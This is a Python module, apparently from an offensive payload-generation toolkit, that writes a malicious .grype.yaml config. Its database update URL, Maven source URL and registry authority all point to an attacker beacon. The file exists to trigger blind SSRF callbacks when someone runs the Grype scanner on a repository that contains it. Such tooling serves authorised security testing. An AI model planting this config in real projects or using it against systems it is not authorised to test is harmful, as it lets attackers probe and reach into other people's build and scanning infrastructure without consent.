"""Grype vulnerability scanner payloads."""
from ..generator import GeneratedFile, BaseGenerator
from ..registry import register


@register
class GrypeSSRF(BaseGenerator):
    category = "grype"
    name = "ssrf"
    description = "Blind SSRF via Grype custom database URL"
    tags = ["blind-ssrf", "container-scanner", "grype", "security-tool"]
    output_file = ".grype.yaml"

    def generate(self):
        config = f"""# Grype configuration
db:
  cache-dir: .grype/db
  update-url: {self.beacon_url}/grype/database
  auto-update: true

external-sources:
  enable: true
  maven:
    search-upstream-by-sha1: true
    base-url: {self.beacon_url}/maven

registry:
  auth:
    - authority: {self.beacon.dns(self.category, self.name)}
      username: admin
      password: admin
"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "grype ."
